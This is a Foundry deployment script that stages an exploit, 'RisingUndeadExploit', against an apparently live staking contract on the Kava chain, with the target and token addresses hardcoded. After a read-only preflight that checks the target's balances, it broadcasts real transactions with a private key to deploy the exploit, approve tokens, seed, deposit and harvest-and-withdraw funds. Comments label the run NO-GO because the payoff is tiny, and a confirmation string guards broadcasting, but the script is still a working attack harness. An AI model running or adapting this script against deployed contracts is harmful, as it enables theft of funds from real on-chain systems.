// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Script.sol";
import "../src/RisingUndeadExploit.sol";

/// @notice Guarded staged reproduction for EX-326 (NO-GO: exit value ~$0.056).
/// Default STAGE=preflight is read-only. Broadcast requires --broadcast + CONFIRM_BROADCAST=YES_BROADCAST_EX326 + PRIVATE_KEY.
contract Execute is Script {
    address constant CHEF = 0xc732471083342a842a728221878327c8DeE8aEDB;
    address constant USDT = 0xB44a9B6905aF7c801311e8F4E76932ee959c663C;
    address constant USDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address constant WKAVA = 0xc86c7C0eFbd6A49B35E8714C5f59D99De09A225b;

    function run() external {
        string memory stage = vm.envOr("STAGE", string("preflight"));
        if (keccak256(bytes(stage)) == keccak256("preflight")) {
            string memory rpc = vm.envString("RPC_URL");
            uint256 forkBlock = vm.envOr("FORK_BLOCK", uint256(0));
            if (forkBlock > 0) vm.createSelectFork(rpc, forkBlock); else vm.createSelectFork(rpc);
            require(block.chainid == 2222, "wrong chain id");
            uint256 usdtBal = IERC20X(USDT).balanceOf(CHEF);
            uint256 usdcBal = IERC20X(USDC).balanceOf(CHEF);
            require(usdtBal == 29_000_000 && usdcBal == 900_800, "state changed: balances");
            console2.log("PREFLIGHT OK chain=2222 chef=0xc732... usdtUnits=", usdtBal);
            console2.log("usdcUnits=", usdcBal);
            console2.log("NO-GO: extracted 29 anyUSDT + 0.9008 anyUSDC exits for only ~$0.056 via Kava DEX pools");
            return;
        }
        require(keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("YES_BROADCAST_EX326")), "ABORT: set CONFIRM_BROADCAST=YES_BROADCAST_EX326 for broadcast");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address deployed = vm.envOr("EXPLOIT_ADDRESS", address(0));
        if (keccak256(bytes(stage)) == keccak256("deploy")) {
            vm.startBroadcast(pk);
            RisingUndeadExploit e = new RisingUndeadExploit();
            console2.log("deployed", address(e));
            vm.stopBroadcast();
        } else {
            require(deployed != address(0), "set EXPLOIT_ADDRESS");
            RisingUndeadExploit e = RisingUndeadExploit(payable(deployed));
            if (keccak256(bytes(stage)) == keccak256("approve")) {
                vm.startBroadcast(pk); e.approveTokens(); vm.stopBroadcast();
            } else if (keccak256(bytes(stage)) == keccak256("seed")) {
                vm.startBroadcast(pk); e.seed(); vm.stopBroadcast();
            } else if (keccak256(bytes(stage)) == keccak256("largeDeposit")) {
                uint256 u = vm.envOr("LARGE_USDT_UNITS", uint256(5_846_774_193));
                uint256 c = vm.envOr("LARGE_USDC_UNITS", uint256(181_612_903));
                vm.startBroadcast(pk); e.largeDeposit(u, c); vm.stopBroadcast();
            } else if (keccak256(bytes(stage)) == keccak256("harvest")) {
                vm.startBroadcast(pk); e.harvestAndWithdraw(); vm.stopBroadcast();
            } else {
                revert("unknown STAGE");
            }
        }
    }
}
